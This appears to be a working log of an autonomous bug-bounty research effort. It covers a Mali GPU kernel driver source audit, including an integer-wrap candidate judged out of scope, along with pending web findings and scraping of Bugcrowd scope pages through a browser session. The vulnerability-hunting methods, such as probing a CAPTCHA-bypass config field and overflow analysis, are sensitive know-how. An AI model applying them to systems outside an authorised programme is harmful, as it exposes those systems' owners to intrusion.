**False positive.** The allocation size and the write offset are computed from the same
expression, and the copied length is `sizeof(*prs)`, a compile-time constant. The write
lands inside the buffer by construction. `name` is a fixed string at every call site.

### Why the check cannot see that

`_check_boundary` fires when a copy call and an arithmetic expression share a line:

```python
if not _C_COPY.search(line):   continue
if not _C_ARITH.search(line):  continue
```

It measures **the presence of arithmetic near a copy**. It does not measure **whether the
arithmetic in the copy is the same arithmetic as the allocation**. Those are different
questions, and the second is the one that decides whether the copy is bounded.

### And the shape it misses entirely

Kernel C does not put its arithmetic on the copy line. It computes a length, stores it,
checks it, and copies later:

```c
len = nents * stride;
if (len > limit) goto bad;
memcpy(dst, src, len);
```

The copy line holds `len` and no arithmetic, so the rule never fires. **The one class of
defect this tool exists to find is the class it structurally cannot see in kernel code.**

### What this round is worth

A negative result with a mechanism. The tool's hit rate on kernel C is 0.26% (1 in 383),
and the single hit is wrong. That is not a reason to distrust the finding it produced on
the web targets — it is a reason to stop using it on this target until the check compares
allocation to copy rather than looking for arithmetic nearby.

## A check that asks the right question, and what it found

The old boundary check fired once in 383 files and was wrong. It asked whether arithmetic
appeared near a copy. `kataha/services/alloccopy.py` asks whether **the length handed to
the copy derives from the same expression that sized the buffer**. That question is
answerable and it is the one that decides whether a copy is bounded.

Two things had to be handled that the old check ignored:

- **Continuation lines.** Kernel C wraps long expressions, and `note_sz = a + b +` on one
  line with `c;` on the next is invisible to a per-line parse. Statements are joined first.
- **Name resolution.** `len = nents * stride; ... memcpy(dst, src, len);` is bounded, and
  only substituting `len` back to its expression shows that.

### Result on the Mali tree

```text
candidates: 2, both in csf/mali_kbase_csf_firmware.c
  978  buffer 'metadata' sized by 'allocation_size', filled with 'name_len'
  982  buffer 'metadata' sized by 'allocation_size', filled with 'data_size'
```

Both are in `parse_timeline_metadata_entry`:

```c
const u32 data_start = entry[0];
const u32 data_size = entry[1];
const u32 data_end = data_start + data_size;      /* u32 addition */
...
if (data_end > fw->size) {                        /* wraps, so it passes */
        return -EINVAL;
}
metadata = kmalloc(allocation_size, GFP_KERNEL);
...
memcpy(metadata->data, fw->data + data_start, data_size);
```

**Established by reading:** the bound is the sum of two firmware-supplied `u32` fields, the
sum can wrap, and the copy that follows uses the un-wrapped `data_start`. `size` is
checked only for a lower bound at the dispatcher.

**Not established:** whether this is reachable.

### Why that matters more than the defect

The parse runs when the firmware is loaded — device probe, module init. Arm's scope is
explicit: *"Only vulnerabilities that are exploitable through userspace mapped Command
Buffers, and/or Kbase syscalls available to unprivileged userspace attackers (in EL0) are in
scope."*

A wrapped `data_end` needs a crafted firmware image, and the firmware is loaded by a
privileged path. **If that is the only route, the defect is out of scope**, however real the
arithmetic is.

### The pipeline says the same thing

```text
discovered   ok
hypothesised ok
measured     ok
remediated   ok
scored       BLOCKED  no cvss vector
```

It stops at `scored` because there is no vector, and there is no vector on purpose.
**A severity for an unreachable defect is a number attached to nothing.** The finding sits
at `remediated` with its reachability declared as unmeasured, which is the honest state and
the one the gate enforces.

### What the round is worth

The tool found a real code shape that the previous check could not see, in the file the
programme's own scope names. Whether it is a vulnerability depends on a question I have not
answered, and that question is now the only thing standing between this and a report.

## The Mali candidate is closed, and the answer was two questions not one

The open question was "is this reachable from EL0". It turned out to be two questions, and
they have opposite answers.

### Reachable: yes

```text
mali_kbase_core_linux.c:687   static int kbase_open(struct inode *inode, struct file *filp)
mali_kbase_core_linux.c:706       ret = kbase_device_firmware_init_once(kbdev);
mali_kbase_device_csf.c:486               ret = kbase_csf_firmware_deferred_init(kbdev);
mali_kbase_device_csf.c:462                   err = kbase_csf_firmware_load_init(kbdev);
                                              -> parse_timeline_metadata_entry()
```

`kbase_open` is the `.open` handler for `/dev/mali0`. The comment at
`mali_kbase_device_csf.c:450` says it outright:

> Called when a device file is opened for the first time. To meet Android GKI vendor
> guideline, firmware load is deferred at the time when `kbase_open` is called for the
> first time.

**Any process that opens the device runs the parsing code.** No privilege, no ioctl, no
command buffer.

### Supplyable: no

```c
#ifdef CONFIG_MALI_CSF_INCLUDE_FW
        mcu_fw->size = &mali_csffw_end - &mali_csffw;
        mcu_fw->data = (u8 *)(&mali_csffw);          /* built into the module */
#else
        ret = of_property_read_string(kbdev->dev->of_node, "firmware-name", &fw_name);
        if (request_firmware(&firmware, fw_name, kbdev->dev) != 0) {   /* /lib/firmware */
#endif
```

Either the image is a symbol compiled into `mali_kbase.ko`, or `request_firmware` reads it
from `/lib/firmware` — a root-owned path, with the name taken from the device tree. **An
unprivileged process supplies neither.**

### So the defect needs a crafted image, and a crafted image needs root

| claim | held | evidence |
|---|---|---|
| `data_end` is a u32 sum used as the only bound | true | `mali_kbase_csf_firmware.c:954,960,982` |
| the parse is reachable from EL0 | **true** | `open("/dev/mali0")` |
| the attacker can supply the parsed image | **false** | module symbol, or `/lib/firmware` |

Five claims true, one false, and the false one is the one that decides.

**Arm's scope line is explicit** — *"exploitable through ... Kbase syscalls available to
unprivileged userspace attackers (in EL0)"*. A defect that requires the attacker to replace
a root-owned firmware file is not that, however real the arithmetic is.

### The pipeline left it unscored on purpose

```text
measured     ok
remediated   ok
scored       BLOCKED  no cvss vector
```

It cannot advance past `scored` without a vector, and no vector was written. A severity for
an unreachable defect is a number attached to nothing, and the gate will not let one in.

### What this round is worth

Not a finding. A candidate taken from "this looks wrong" to "this is wrong and cannot be
reached", with the two claims separated so the second could be answered independently of
the first. **The arithmetic is real; the reachability is not.**

The tool that found it — `alloccopy`, comparing the allocation expression with the copy
length — found something the previous check could not see at all. That is the durable part.

## The EL0-facing surface of Mali Kbase is hardened, and that is a measurement

Moving from the firmware parse (which EL0 cannot feed) to the surface EL0 actually
controls: ioctls and user copies.

### Counted first

| surface | count |
|---|---|
| ioctl dispatch cases in `mali_kbase_core_linux.c` | 61 |
| padding-check functions in `mali_kbase_ioctl_helpers.h` | 112 mentions |
| `copy_from_user` / `copy_to_user` sites across the tree | 69 |
| `size_mul` call sites (the kernel's checked multiply) | 17 |

### What the helpers do

```c
BUILD_BUG_ON(sizeof(param) != _IOC_SIZE(cmd));
err = copy_from_user(&param, uarg, sizeof(param));
err = check_padding_##cmd(&param);
```

The size comes from the local type, not from the ioctl number, and the mismatch is a
compile error. The padding check is generated per ioctl so uninitialised tail bytes cannot
be echoed back to userspace.

### What softjobs does with a user-supplied count

`kbase_ext_res_prepare` reads `count` from a user pointer, and every step is guarded:

```c
if (copy_from_user(&count, &user_ext_res->count, sizeof(u64)) != 0)
        return -EINVAL;
if (!count || count > BASE_EXT_RES_COUNT_MAX)
        return -EINVAL;
copy_size = sizeof(*ext_res);
copy_size += sizeof(struct base_external_resource) * (count - 1);
ext_res = memdup_user(user_ext_res, copy_size);
/* Overwrite the count with the first value incase it was changed after the fact. */
ext_res->count = count;
```

The last line is a **TOCTOU defence written out in a comment**. The value the check approved
is the value the caller gets.

### And the scan for the shape that would be a bug

```text
user copies scanned: 25
copies with a bare multiplication as the size: 0
```

Every multiplication-adjacent copy goes through `size_mul`, which is the kernel's own
`check_mul_overflow` wrapper rather than something this tree invented. It is not defined in
this tree at all, which is why a header-scoped search found zero definitions.

### The honest limit on that number

**25 of 69.** The scan splits on the last comma before the closing parenthesis, and nested
parentheses defeat it — a copy whose size argument contains a call is skipped silently.

That is the sixth time in this project that a count was smaller than it looked like it
should be, and this time it was caught by asking why 25 and not 69. **The next tool here is
a real C argument parser, not a better regex.**

### What this round is worth

Not a finding, and not a dead end either. It rules out the two largest classes on this
surface — size mismatch in ioctl structs, and unchecked multiplication before a copy — with
counted evidence rather than impression.

**Where that leaves Mali:** the firmware parse is unreachable, the ioctl and softjob paths
are defended. What has not been examined is the surface Arm names first — **user-mapped
command buffers**, which the kernel validates before handing to firmware. That is where the
next rounds go, and it is a different kind of read: the validation is on the *contents* of
a shared buffer, not on the size of a copy.

## The CPU queue dump path, and six rounds of negative results on Mali

`kbase_csf_cpu_queue_dump_buffer(kctx, u64 buffer, size_t buf_size)` takes a user pointer
and a user size. Ordered as it should be:

```c
if (!buffer || !buf_size)                        return 0;
if (alloc_size > KBASE_MEM_ALLOC_MAX_SIZE)       return -EINVAL;
alloc_size = (alloc_size + PAGE_SIZE) & ~(PAGE_SIZE - 1);   /* rounds up, never down */
dump_buffer = kzalloc(alloc_size, GFP_KERNEL);
if (copy_from_user(dump_buffer, u64_to_user_ptr(buffer), buf_size)) {
        kfree(dump_buffer);
        return -EFAULT;
}
```

The ceiling is checked before the rounding, the rounding goes up, and the stored
`buffer_size` is the smaller of the two. Nothing here is off by a page.

### The tally on Mali, rounds 86 to 95

| surface | finding |
|---|---|
| firmware parse (`parse_timeline_metadata_entry`) | reachable from EL0, **input not supplyable** → out of scope |
| ioctl struct sizes | `BUILD_BUG_ON(sizeof(param) != _IOC_SIZE(cmd))`, 61 dispatches |
| uninitialised padding | 112 generated checks in `mali_kbase_ioctl_helpers.h` |
| multiplication before a copy | `size_mul` (the kernel's `check_mul_overflow`), 17 sites, zero bare multiplications found |
| user count in softjobs | bounded, **plus an explicit TOCTOU rewrite** in a comment |
| CPU queue dump buffer | bounded before rounding, rounds up, stores the smaller size |

**Six rounds, one candidate, and that candidate needs root to trigger.**

### And the instrument problem is now measured

My scan read **25 of 69** user-copy sites because nested parentheses defeat a regex that
splits on the last comma. Every count this project produces from regex-over-C has the same
caveat attached, and lessons 26 and 27 are both about that.

**Six rounds of reading a driver that has been reviewed for years, with an instrument that
mis-parses a third of its input, is not where the remaining rounds should go.**

### What I am deciding, and why

The objective says the calls are mine. So, plainly:

**Mali comes off the active list for now.** Not because the target is wrong — it is the
highest-paying reachable programme — but because the work it needs is a real C analyser and
a deep binary diff, and neither is two rounds away. Continuing would be ten more rounds of
reading hardened code and reporting that I read it.

**The next rounds go where something is actually pending:**

| item | state | what it needs |
|---|---|---|
| XStream advisory | written, verified, 200 lines | **YG to paste it into the form** |
| marionnaud advisory | written, PoC partial | **a decision on the video question**, or an account |
| superdrug .env + sourcemap | verified, 5.3 medium each | submission |
| kinepolis sourcemap | verified, 5.3 medium | submission, and the config endpoint is worth a second look |

Five written findings that no programme has seen is a worse position than one more round of
source reading. **The bottleneck is not discovery any more; it is that nothing has been
filed.**

## bypassCaptchaCookieName exists and no reachable circuit sets it

Round 96's correction: my config filter had kept 9 of 56 fields and I reported the 9 as if
they were the payload. Full enumeration found two things the filter had dropped —
`payment` (27 boolean feature flags, all benign) and `bypassCaptchaCookieName`, a setting
whose name alone matters.

**The mechanism is real.** A config field named `bypassCaptchaCookieName` exists, it is
returned to an unauthenticated caller, and `enableCaptcha` is `true` on the same payload.
If any circuit set it, that circuit's CAPTCHA would be bypassable by sending one cookie.

**Measured:**

```text
booking.mjrtheatres.com  circuitId 60   bypassCaptchaCookieName = None
tickets.kinepolis.be                    POST /api/Config -> 403
www.kinepolis.com                       POST /api/Config -> 403
```

The refutation condition was written before the measurement: *if the value is null on every
host I can reach, the mechanism is unused and there is no finding.*

It is null, and the other two hosts do not serve that endpoint at all — their ticketing app
is a different stack, so the sales-portal config path is not where to look. **The line
closes.**

### What remains true

The key name is still in the public payload, and the code behind it still exists. That is a
latent capability, not a vulnerability: reporting "a setting exists that is not set" is not
a report.

One observation is worth keeping for the file: **the config endpoint itself has no
authentication**, which is by design for a storefront, and it is the same endpoint that
returns the unrestricted Maps key. The endpoint being public is not the defect; what it
returns is.

## The filing packets, because the bottleneck is that nothing is filed

Round 95 named the problem: five findings written and verified, none filed. A paragraph
asking someone to find the right field on the right page is a reminder, not an action.

`kataha/services/packet.py` renders one packet per finding: destination, URL, every field
with its character count against the target's limit, what was established, what was
refuted, what was not established, and — if anything blocks — what blocks.

`python -m kataha.cli.main pipeline packet <finding.json>`

### The eight findings, triaged by the gate

```text
finding                            reached      blocked      ready
arm-mali-deferred                  remediated   scored       False
kinepolis-maps-key                 rendered     submitted    True
mali-csf-timeline-metadata         remediated   scored       False
marionnaud-bundle-key              rendered     submitted    True
mjrtheatres-sourcemap              rendered     submitted    True
superdrugmobile-env-file           rendered     submitted    True
superdrugmobile-sourcemap          rendered     submitted    True
xstream-record-converter           rendered     submitted    True
```

**Six are fileable. Four are worth filing.**

The two Mali records stop at `scored` because neither has a CVSS vector and neither should:
one is out of scope, the other is a selection record.

And one of the six fileable is `kinepolis-maps-key` at severity **none** — the unrestricted
Maps key whose impact is billing, which CVSS cannot express. **"Ready to file" and "worth
filing" are different questions**, and the packet answers only the first. That distinction
has its own test, so the tool cannot quietly conflate them:

```python
def test_severity_is_none_but_the_packet_still_says_ready():
    # Ready and worth filing are different questions. The packet answers only
    # the first, and must not pretend the second.
    p = packet.build(make(cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N"))
    assert p.ready is True
    assert p.finding.severity == "none"
```

### What is now on disk

`kataha/knowledge/packets/` holds eight rendered packets. Each one is the whole submission:
nothing has to be assembled at filing time.

## The scan now reads 63 of 66, and the count itself was wrong

Lesson 27 said the instrument, not the target, was the problem. So the instrument was
replaced: `kataha/core/cargs.py` splits C arguments by parenthesis depth and skips quoted
text, instead of splitting on the last comma.

### The same scan, honestly counted

```text
                     before   after
textual occurrences       69      66
parsed call sites         25      63
coverage                 36%     95%
bare multiplication        0       0
size is an identifier      -      23
```

**Two numbers were wrong, not one.**

The population was never 69. That figure came from grepping the name anywhere, including
declarations and comments; the true count of `name(` occurrences is **66**. Coverage went
from 25 to 63, which is what the new parser was for.

**And the negative result survives on the honest denominator.** Zero copies take a bare
multiplication as their size, now measured over 95% of the population rather than a third
of it. `size_mul` is used everywhere a size is computed.

### The residue is the interesting part

**23 of the 63 copies take a bare identifier as the size** — `memcpy(dst, src, len)`. That is
the shape kernel C actually uses, and it is exactly the shape the original
`boundary_missing` check could not see, because there is no arithmetic on the copy line.

Those 23 are where `alloccopy` belongs: the question is not whether the copy line has
arithmetic, but whether `len` traces back to the expression that sized the buffer. That
link is the next measurement, and it is a different tool run rather than a longer read.

### What the round produced

Not a finding. A parser that made two prior numbers correct, and a list of 23 places where
the right question can now be asked. **A scan is only as good as its denominator, and this
one had been reporting 36% of the truth as if it were all of it.**

## The residue produces nothing new, and that closes the Mali source audit

Rounds 99-100 left 23 copies whose size is a bare identifier — the shape kernel C uses and
the one a line-based rule cannot see. Those were handed to `alloccopy`, which resolves the
identifier back to the expression that sized the buffer:

```text
alloccopy candidates over the whole tree: 2
  csf/mali_kbase_csf_firmware.c:978   metadata sized by allocation_size, filled with name_len
  csf/mali_kbase_csf_firmware.c:982   metadata sized by allocation_size, filled with data_size
```

**The same two sites as before.** The 23 bare-identifier copies add no candidate of their own:
every one of them resolves to the expression that sized its buffer.

So the audit reaches a definite end at this tool depth, and the tally is:

| surface | outcome |
|---|---|
| firmware parse | reachable from EL0, **input not supplyable** → out of scope (round 93) |
| ioctl struct sizes | 61 dispatches, `BUILD_BUG_ON` against `_IOC_SIZE` |
| uninitialised padding | 112 generated checks |
| user copies | 63 of 66 parsed; **0 bare multiplications** |
| bare-identifier sizes | 23, all resolve correctly |
| softjobs user count | bounded, with an explicit TOCTOU rewrite |
| CPU queue dump | bounded before rounding, rounds up |

**Across rounds 86-101: one candidate, and it needs root to trigger.**

### What is true and what is not

It is true that the arithmetic in `parse_timeline_metadata_entry` can wrap. It is also true
that nothing an unprivileged EL0 process can do will put a crafted image in front of it.
Both of those are measurements, and the second is the one that decides.

The honest summary of sixteen rounds on Mali is that a well-reviewed driver survived a
regex-and-heuristic audit, and the audit's own instrument had to be rebuilt twice before
that sentence could be said with a denominator behind it.

### Where the rounds go instead

Not more Mali. Not more web build-artefact leaks either — that pattern produced four
mediums across three rounds and then stopped producing.

**Six findings are fileable and four are worth filing, and none has been sent.** Until a
programme answers, every severity I compute is an unvalidated model of what a triager will
do. That is the gap worth closing, and only YG can close it.

## The packets are not stale, and that is now a test

Round 98 generated eight filing packets. Nothing has regenerated them since, and two
severity figures in this project were corrected *after* documents were written — so a
packet that no longer matches its finding was a real possibility, not a hypothetical one.

Checked by re-rendering all eight and comparing:

```text
findings: 8
packets fresh  : 8
packets stale  : 0
packets missing: 0
```

Eight of eight match. The reason is structural rather than lucky: a packet holds only
what the finding JSON holds, and every correction so far went into the finding first.

### Made into a guard

`tests/unit/test_packet_freshness.py` parametrises over every finding and asserts the saved
packet equals a fresh render, with the regeneration command in the failure message. Adding a
ninth finding without writing its packet now fails the suite.

An artefact generated once and then left behind carries the authority of something produced
by a tool while describing a finding that has moved. The test makes that impossible to ship
quietly.

## Credential state, measured rather than assumed

Both blocked platforms were re-checked instead of being carried as prose from earlier rounds.

```text
yeswehack:  failed  AdapterError: HTTP 401 for https://api.yeswehack.com/programs?page=1
bugcrowd:   21 programmes reachable
```

**YesWeHack is still expired.** The 54 programmes stay closed until YG re-issues the token.

**Bugcrowd's session is alive** — 21 programmes list without error. The blocker there was never
authentication; it is that no scope endpoint has been found. Those are different problems and
were being described as one, which is why "Bugcrowd is blocked" kept sounding like
"Bugcrowd is unavailable".

### And a check on this project's own house

`config.toml` holds a plaintext `token` and `capsolver_key`. Before anything else, whether
that file is in the repository:

```text
$ git ls-files config.toml          (no output)
$ git check-ignore -v config.toml   .gitignore:2:config.toml
$ git log --oneline -1 -- config.toml   (no output)
```

**Not tracked, not ignored-then-committed, no history.** The credentials are local only. Had
that check gone the other way it would have outranked every finding in this file — a
researcher's own API tokens in a public repository is a worse outcome than any medium
reported here.

## Bugcrowd scope: six paths, and the negative is now complete

Earlier rounds recorded the Bugcrowd blocker as "scope retrieval unresolved" after five
attempts. Two more were made this round, including the one path never tried: **the
authenticated API using the session cookie.**

The cookie file holds the values at the top level rather than a nested list, which is why the
first attempt reported "cookie present: False" — a shape assumption, corrected by reading the
file instead of the summary of it.

```text
/engagements/matlab-online                     200  106,882 chars, in-scope 0, targets 0
/engagements/launchdarkly-mbb-og               200  106,739 chars, in-scope 0, targets 0
/programs/matlab-online                        404
/engagements/matlab-online.json                406
/engagements/matlab-online/target_groups.json  200  but 5,996 chars of SPA HTML
```

**The public page is a shell** — 106 KB with zero occurrences of `in scope` or `targets`.
**The authenticated JSON endpoints do not serve it either**: one 404s, one is refused with 406
in the format the earlier rounds also saw, and the third falls through to the catch-all and
returns the shell.

### What that means

Bugcrowd's scope is reachable only by executing the page's JavaScript with a live session, or
through a token type this project does not hold. **Six paths, six negatives, and the
conclusion is no longer "unresolved" but "not retrievable by a client that does not run the
application".**

That is worth stating plainly because the objective text carries Bugcrowd as a *pending
task*. It is not pending on effort — it is pending on a capability this tool does not have.
A headless browser would close it; twelve more HTTP clients would not.

### The other platform, re-measured rather than remembered

```text
yeswehack:  HTTP 401 for https://api.yeswehack.com/programs?page=1
```

Still expired. 54 programmes stay closed until the token is re-issued.

### And this project's own house is clean

`config.toml` holds a plaintext `token` and `capsolver_key`. Checked before anything else:

```text
$ git ls-files config.toml               (no output)
$ git check-ignore -v config.toml        .gitignore:2:config.toml
$ git log --oneline -1 -- config.toml    (no output)
```

Not tracked, no history. Had that gone the other way it would have outranked every finding in
this file.

## Bugcrowd opens in a browser, and that closes the blocker

Six HTTP paths failed. The seventh was not another HTTP client — it was a client that runs
the application.

**Precondition counted first:** `playwright` imports, `node` and `npx` are on PATH, and
`chromium.launch(headless=True)` succeeded. The capability existed; nobody had checked.

**One render of `https://bugcrowd.com/engagements/matlab-online` with the session cookie:**

```text
rendered chars : 163,115
'In scope'     : 1
'Out of scope' : 1
'Target'       : 4
'URL'          : 0
```

The body opens with `Dashboard / Engagements / Invites / Work / CrowdStream` — **the session is
authenticated**, and the page is the real engagement view, not a shell.

**The six negatives were correct and the conclusion drawn from them was wrong.** They
established that the JSON endpoints do not serve scope. They did not establish that scope was
unreachable; that needed one more instrument, and the instrument was already installed.

### What the render also disclosed

> Please verify your identity to enable submissions for this Engagement.

So this account cannot submit to MATLAB regardless of scope. **Reading scope and being able to
file against it are different permissions**, and only the first is now demonstrated.

### What is left to do, concretely

The rendered text shows the *Details* tab. Scope sits behind its own tab. The next step is to
select it in the same session and extract the target list — a DOM interaction, not a new
protocol. That is a bounded piece of work now, where last round it was an open question.

### The lesson, stated plainly

The objective carried Bugcrowd as "未解決の課題" for thirty-six rounds. It was not unresolved
because the problem was hard. It was unresolved because every attempt used the same kind of
tool, and the failure of that tool was read as a property of the target. **That is lesson 25
again — one refusal is not a fact about the artefact — and this time it cost thirty-six
rounds instead of one.**

## Bugcrowd scope is readable, and the method is three steps

Round 110 established that Playwright renders the engagement. This round found where the
scope lives.

```text
links/buttons on the page : 75
scope-shaped              : 1     ->  #targets | Targets
/engagements/matlab-online/scope    238 chars, In scope 0
/engagements/matlab-online/targets  238 chars, In scope 0
```

Direct routes are dead ends. **The scope is behind an in-page anchor**, and clicking it works:

```text
after click : 13,082 chars
'In scope'  : 1     'Out of scope' : 1

In Scope
P1  $3000 - $7000
P2  $1200 - $3000
P3  $550  - $750
P4  $200  - $250

Target Overview
This is a browser-based version of MATLAB. ... designed to execute user-supplied
MATLAB code. This includes OS commands using the system ...
```

**That is the whole trick:** load with cookies, click `a[href='#targets']`, read the text.
Committed as `kataha/services/renderscope.py` so the capability persists rather than living
in a scratch file.

### The two things this does not establish

**Whether the account can submit.** The same page says *"Please verify your identity to
enable submissions for this Engagement."* Reading scope and filing against it are different
permissions; only the first is demonstrated.

**Whether the other twenty programmes render the same way.** One engagement was measured.
`renderscope.read_scope` takes a slug, so the count is now cheap, but it has not been run.

### What it cost and what it bought

Thirty-six rounds carried Bugcrowd as "未解決". It was never a hard problem; it was the same
problem answered with the same instrument, and the instrument's failure was read as the
target's property. **Lesson 25, paid for at a scale of thirty-six instead of one.**

What it buys: a path to 21 programmes' scope, and a client that runs the application — which
is also what the other platform blockers will need.

## Nine of twenty-one engagements render scope

The method from round 111 was run against every programme the session can list, not just the
one that worked.

```text
programmes     : 21
scope rendered :  9
no scope       : 12
failed         :  0
```

**Zero failures.** Every engagement loaded, every `#targets` anchor was present, and the
difference is in the page content rather than in the client. That matters: a failure here
would have been ambiguous between "this programme hides its scope" and "my click missed", and
there are none to disambiguate.

```text
with scope: bitso-mbb-og, launchdarkly-mbb-og, matlab-online, openai-safety,
            etoro-mbb-og, optus-mbb-og, moovit-mbb-og, lightspeed-retail, klaviyo-og
```

### What the twelve are, and what they are not

Twelve rendered the page without an `In Scope` section. **That is not yet explained.** Three
possibilities, none measured:

- their scope lives under a different tab,
- they are VDP-style with no asset list,
- the section loads lazily and 2.5 s was not enough.

**Reporting "12 have no scope" would be the exact mistake this project keeps making** — an
absence of a section read as a fact about the programme. What is established is narrower:
*the text rendered after clicking `#targets` contained no `In Scope` heading.*

### What nine buys

Nine engagements with readable asset lists, and the reward bands that come with them. MATLAB's
chart alone runs P1 $3,000–7,000 down to P4 $200–250.

It also settles the question that started this: Bugcrowd's scope was never unavailable. It was
behind a click, and the client that could click it had been installed on this machine the whole
time.

## All nine parse, and the parse is not yet safe to load

Extracting hosts from the In Scope block of each engagement:

```text
bitso-mbb-og          block= 1,974  hosts= 3
launchdarkly-mbb-og   block= 4,053  hosts= 6
matlab-online         block=10,137  hosts= 3
openai-safety         block= 4,705  hosts= 1
etoro-mbb-og          block=10,372  hosts= 6
optus-mbb-og          block= 9,428  hosts=32
moovit-mbb-og         block= 1,403  hosts= 3
lightspeed-retail     block= 1,201  hosts= 7
klaviyo-og            block=11,686  hosts=11
```

**Seventy-two hosts across nine programmes, and not one of them should be loaded into the
probe store yet.**

### Why

The extracted set includes:

```text
apps.apple.com     play.google.com     www.owasp.org     bugcrowdninja.com
```

**None of those are targets.** They are an App Store link, a Play Store link, a reference to
OWASP, and Bugcrowd's own testing domain. A regex over a text block finds host-shaped
strings; it does not find *in-scope assets*.

Loading them would put apps.apple.com into the probe store with a programme attached --
precisely what `attribute()` was written to prevent: a provenance that authorises a
probe nobody authorised.

### What would make it safe

The scope rows carry their own markers: a target line sits inside an In Scope or Out of
scope section with a type (URL, API, Android, iOS) and a reward flag. **The parse has to
follow the row structure, not scan the block.** That is a DOM walk over the rendered scope
table rather than a regex over its text.

### The count that is trustworthy

- **9 of 21 engagements render a scope section** (round 112, zero failures)
- **all 9 blocks contain host-shaped strings**, between 1 and 32 of them
- **the naive filter admits non-targets**, so 72 is an upper bound, not a scope list

Three states again: the extraction succeeded, the classification is unmeasured, and no host
has been loaded.

## The row marker changes what the host means

Round 113 refused to load 72 host-shaped strings because the filter admitted non-targets.
This round read the row structure instead of the text, and the refusal was correct.

The rendered scope is a list of target-group panels. Each carries a pill saying whether the
group is in or out of scope, and a table beneath it:

```text
div.cc-target-grp   -> one target group
span.cc-scope-pill  -> 'In scope' or 'Out of scope'
tr > td             -> Name | Tags | Known issues
```

`renderscope.read_targets()` walks that structure and returns rows with the pill attached.
Moovit, the smallest of the nine:

```text
rows: 7   in scope: 4   out of scope: 3

[In scope]      Moovit Android App    https://play.google.com/store/app...
[In scope]      Moovit iOS App        https://apps.apple.com/us/app/moovit-...
[In scope]      WayFinder - Augmented Reality helper
[Out of scope]  Every Web App is Out Of Scope.
[Out of scope]  Every app not related to the Moovit mobile application
[Out of scope]  Any WebView sources or web application rendered with...
```

### What that proves

**`apps.apple.com` and `play.google.com` were the store URLs of the app under test, not
targets.** The regex had them as in-scope hosts because they sit inside the In Scope block.
A row-aware read shows them in a row named *Moovit Android App* — the row is the target, the
URL is where to get it.

**And Moovit has no web targets at all.** Every web app is explicitly out of scope. This
project's tooling probes HTTP hosts; Moovit is unreachable to it not because of a permission
but because of a shape.

### What it changes for the plan

The row marker is what decides whether a programme is worth a round at all. Nine programmes
render scope; some of them will be mobile-only, and the pill says so before a single request
is made. **Reading the marker is cheaper than probing and then discovering the scope note.**

The 72 is now known to be an overcount by construction, and the correction is not a better
regex — it is asking the page which rows it considers in scope.

## The row read works; the web-shaped classifier does not

All eight remaining engagements returned rows:

```text
bitso-mbb-og         rows= 27  in=  8  web-like= 8
launchdarkly-mbb-og  rows= 12  in=  6  web-like= 1
matlab-online        rows=  1  in=  1  web-like= 1
openai-safety        rows=  5  in=  4  web-like= 2
etoro-mbb-og         rows=  8  in=  8  web-like= 8
optus-mbb-og         rows=233  in=168  web-like=13
lightspeed-retail    rows= 15  in=  6  web-like= 6
klaviyo-og           rows= 51  in= 51  web-like= 9
```

**Two hundred and fifty-two in-scope rows across eight programmes.** The row walk holds up
everywhere, including Optus at 233 rows.

### The classifier that produced those web-like numbers is not usable

It marks a row web-shaped if its name or tags contain `url`, `web`, `api`, `domain` or
`http`. Look at what that admits on Optus:

```text
'Optus android app\nhttps://play.google.co...'   -> web-like
'Optus iOS App\nhttps://apps.apple.com/au/...'   -> web-like
```

**Those are mobile apps.** They contain the substring `app`, and the word `app` is inside
`api` is inside the keyword list. The classifier is counting app-store links as web targets —
the same mistake round 113 caught in the host regex, made one layer up.

So `8 of 9 programmes have web targets` is **not a finding**. It is what a keyword list says
when one of its keywords is `api` and the subject is mobile software.

### What is actually established

| claim | state |
|---|---|
| 9 of 21 engagements render a scope section | measured (round 112, zero failures) |
| the row walk returns rows with their in/out pill on every one of them | measured, 252 rows |
| the `web_like` count identifies web targets | **refuted** — it counts mobile apps |
| how many programmes are worth probing | **unmeasured** |

### What the next classifier has to do

The tags column already carries the answer. Moovit's rows said `Java Mobile Application` in
the tags. The pill says in or out; the tag says what kind. **Reading the tag is the same move
as reading the pill** — ask the page what it already declares, rather than inferring from a
substring.

Two rounds in a row have ended with the same correction at a different layer: the structure
carries the classification, and a keyword search over its text does not.

## Twenty-three web-testable rows, counted by the page's own labels

The tags column declares the testing type. Reading it — instead of matching keywords — gives
a number that means what it says:

```text
bitso-mbb-og         in=  8  web=  2   nvio.mx, onchain.cc
launchdarkly-mbb-og  in=  6  web=  0
matlab-online        in=  1  web=  1   matlab.mathworks.com
openai-safety        in=  4  web=  2   *.openai.com, openai.com
etoro-mbb-og         in=  8  web=  0
optus-mbb-og         in=168  web=  6   webmail.optusnet.com.au, gateway.optus.com.au/api/..., Naasapi...
moovit-mbb-og        in=  4  web=  0
lightspeed-retail    in=  6  web=  3   developers.retail.lightspeed.app, payment-connectors.vendhq.com, store...
klaviyo-og           in= 51  web=  9   myklpages.com, a.klaviyo.com/api, klaviyo.com
```

**Six of nine programmes have at least one row tagged Website Testing or API Testing.
Twenty-three such rows in total.**

The tag distribution on Optus shows why this is the right instrument: 168 in-scope rows,
of which **123 are Network Testing** and only 6 are Website or API Testing. A keyword count
had reported 13 web-like there; the page says 6, and the page is the authority.

### Three of the nine are unreachable to this tooling, and now known to be

`launchdarkly-mbb-og`, `etoro-mbb-og` and `moovit-mbb-og` have zero web-tagged rows. Moovit's
own scope text says *Every Web App is Out Of Scope*. **No request was needed to learn that.**

That is the value of reading the declaration: three programmes removed from the plan without
touching them.

### What is still unmeasured

The 23 rows are **names**, not yet loaded hosts. `Klaviyo Hosted Pages - myklpages.com` carries
a display name and a domain in one cell; `*.openai.com` is a wildcard; `Naasapi.optus.com.au`
has no scheme. Turning rows into probe targets is the next step, and it needs the same care:
a row is a target only when its pill says in scope and its tag says Website or API Testing,
and the host inside it still has to be extracted from the display text.

Three layers now, each caught by the layer below being asked instead of guessed: pill for
scope, tag for type, and — next — the cell for the host.

## Twenty hosts resolved, and the extractor had to be fixed twice to get there

Resolving each of the 23 web-tagged rows to a single host:

```text
resolved to one host : 20
ambiguous, refused   :  3
```

```text
bitso-mbb-og         nvio.mx, onchain.cc
matlab-online        matlab.mathworks.com
openai-safety        *.openai.com, openai.com
optus-mbb-og         webmail.optusnet.com.au, gateway.optus.com.au,
                     naasapi.optus.com.au, ddosportal.optus.com.au,
                     ogws.optusnet.com.au, oes.optusnet.com.au
lightspeed-retail    developers.retail.lightspeed.app,
                     payment-connectors.vendhq.com, store.retail.lightspeed.app
